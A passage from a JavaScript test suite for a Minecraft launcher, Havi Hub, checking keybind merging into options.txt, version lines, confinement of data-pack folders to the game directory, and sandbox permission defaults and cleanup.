    assert.deepEqual(events.filter(([ch]) => ch === 'modpack:keys').map(([, x]) => [x.id, x.name]), [[a.id, 'Keys pack']]);
    assert.match(await optionsOf(a.id), /key_key\.drop:key\.keyboard\.q/);
    // the person chose theirs: their keys, the pack's other options stay
    assert.equal(await instances.applyKeysTo(a.id), true);
    const after = await optionsOf(a.id);
    assert.match(after, /key_key\.drop:key\.keyboard\.g/);
    assert.match(after, /fov:0\.0/);
    // options without keys: the person's are applied, nobody is asked
    events.length = 0;
    const b = await mp.installMrpack(await pack('Options pack', 'fov:0.5\n'), {});
    assert.equal(b.keys, 'applied');
    assert.equal(events.filter(([ch]) => ch === 'modpack:keys').length, 0);
    assert.match(await optionsOf(b.id), /key_key\.drop:key\.keyboard\.g/);
    // no options.txt in the pack: the one Havi Hub wrote stays, nothing to ask
    const c = await mp.installMrpack(await pack('Plain pack', null), {});
    assert.equal(c.keys, null);
    assert.match(await optionsOf(c.id), /key_key\.drop:key\.keyboard\.g/);
    // no keys of the person's own: nothing to ask
    await cfg.replaceKey('inGameDefaults', { ...before, enabled: true, keys: {} });
    const d = await mp.installMrpack(await pack('Keys pack 2', 'key_key.drop:key.keyboard.q\n'), {});
    assert.equal(d.keys, null);
  } finally {
    await cfg.replaceKey('inGameDefaults', before);
  }
});

// Minecraft upgrades an options.txt from its "version:" line; with none it
// runs the upgrade for pre-1.13 numeric keys, which fails on
// "key.keyboard.g" and throws the whole file away. Havi Hub's files say they
// are current; one the game saved keeps its own version.
test('options.txt written by Havi Hub says which version it is', async () => {
  const before = cfg.get().inGameDefaults;
  await cfg.replaceKey('inGameDefaults', { ...before, enabled: true, keys: { 'key.drop': 'key.keyboard.g' } });
  try {
    const id = await instances.create({ name: 'Options version', mcVersion: '26.2', loader: 'fabric', loaderVersion: '0.20.1' });
    const file = path.join((await instances.get(id)).gameDir, 'options.txt');
    const lines = fs.readFileSync(file, 'utf8').split('\n');
    assert.equal(lines[0], 'version:999999');
    assert.ok(lines.includes('key_key.drop:key.keyboard.g'));
    // a file the game saved: its version stays
    fs.writeFileSync(file, 'version:4440\nfov:0.0\nkey_key.drop:key.keyboard.q\n');
    assert.equal(await instances.applyKeysTo(id), true);
    const after = fs.readFileSync(file, 'utf8');
    assert.match(after, /^version:4440$/m);
    assert.doesNotMatch(after, /999999/);
    assert.match(after, /^key_key\.drop:key\.keyboard\.g$/m);
  } finally {
    await cfg.replaceKey('inGameDefaults', before);
  }
});

// A profile's data packs for every world: only a folder of its own
test('data packs: the folder of the settings only when it is on and in the game folder', async () => {
  const { Content } = require('../src/main/prism/content');
  const content = new Content(instances, tmp);
  const { id } = await instances.create({ name: 'Packs', mcVersion: '26.2' }).then((x) => (typeof x === 'string' ? { id: x } : x));
  const game = (await instances.get(id)).gameDir;
  fs.mkdirSync(path.join(tmp, 'private'), { recursive: true });
  const out = path.relative(game, path.join(tmp, 'private'));
  const set = (rel, on = 'true') => instances.setSettings(id, { GlobalDataPacksPath: rel, GlobalDataPacksEnabled: on });
  for (const [rel, on, want] of [[out, 'true', 'datapacks'], [path.join(tmp, 'private'), 'true', 'datapacks'], ['a/../../x', 'true', 'datapacks'], ['', 'true', 'datapacks'], ['global_packs/datapacks', 'true', path.join('global_packs', 'datapacks')], ['global_packs/datapacks', '1', path.join('global_packs', 'datapacks')], ['global_packs/datapacks', 'false', 'datapacks']]) {
    await set(rel, on);
    assert.equal(await content.folderFor(id, 'datapacks'), path.join(game, want), `${rel} ${on}`);
    assert.equal(await content.ownFolder(id, 'datapacks'), path.join(game, want));
  }
  // from someone else's profile, one out of it doesn't come in
  const { settleImported } = require('../src/main/prism/launchsettings');
  const c = new IniFile('[General]\nConfigVersion=1.3\nGlobalDataPacksEnabled=true\nGlobalDataPacksPath=../../x\n');
  settleImported(c);
  assert.deepEqual([c.get('GlobalDataPacksPath'), c.get('GlobalDataPacksEnabled')], [undefined, 'false']);
  const ok = new IniFile('[General]\nConfigVersion=1.3\nGlobalDataPacksEnabled=true\nGlobalDataPacksPath=global_packs/datapacks\n');
  settleImported(ok);
  assert.equal(ok.get('GlobalDataPacksPath'), 'global_packs/datapacks');
});

// Deleting a profile and making another with its name (a modpack again)
test("a new profile has nothing of what an earlier one of its name was given in the sandbox", async () => {
  const sb = require('../src/main/sandbox');
  const give = (id) => cfg.update({ sandbox: { off: [...(cfg.get().sandbox.off || []), id], allow: { [id]: { camera: true } }, ack: { [id]: { mic: ['a'] } }, netProfile: { [id]: 'all' }, netAllow: { [id]: ['a.example'] }, netSeen: { [id]: [{ host: 'a.example' }] } } });
  await give('Again');
  await give('Another');
  const made = await instances.create({ name: 'Again', mcVersion: '26.2' });
  assert.equal(typeof made === 'string' ? made : made.id, 'Again');
  const s = cfg.get().sandbox;
  assert.doesNotMatch(JSON.stringify(s), /Again/);
  assert.deepEqual(sb.settingsOf(cfg.get()).off, ['Another']);
  assert.equal(s.netProfile.Another, 'all');
  await cfg.forgetProfile('Another');
  assert.doesNotMatch(JSON.stringify(cfg.get().sandbox), /Another/);
  // nor its history and the rest of what is kept by its name (app/services.js)
  const { Instances } = require('../src/main/prism/instances');
  const forgotten = [];
  Instances.onNew = async (id) => forgotten.push(id);
  try {
    await instances.create({ name: 'Once more', mcVersion: '26.2' });
  } finally {
    Instances.onNew = null;
  }
  assert.deepEqual(forgotten, ['Once more']);
});

test("the settings of a new Havi Hub are the sandbox's own defaults: no Downloads", async () => {
  const { AppConfig: Config } = require('../src/main/appconfig');
  const { settingsOf } = require('../src/main/sandbox');
  const fresh = async (saved) => {
    const dir = fs.mkdtempSync(path.join(tmp, 'config-'));
    if (saved) fs.writeFileSync(path.join(dir, 'config.json'), JSON.stringify(saved));
    const c = new Config(dir);
    await c.load();
    return c.get();
  };
  const one = await fresh();
  const own = settingsOf({});
  for (const [k, v] of Object.entries(one.sandbox)) if (k in own) assert.deepEqual(v, own[k], k);
  assert.equal(settingsOf(one).downloads, false);
  // one that never chose gets it too; a choice stays
  assert.equal(settingsOf(await fresh({ sandbox: { off: ['x'] } })).downloads, false);
  assert.equal(settingsOf(await fresh({ sandbox: { downloads: true } })).downloads, true);
});
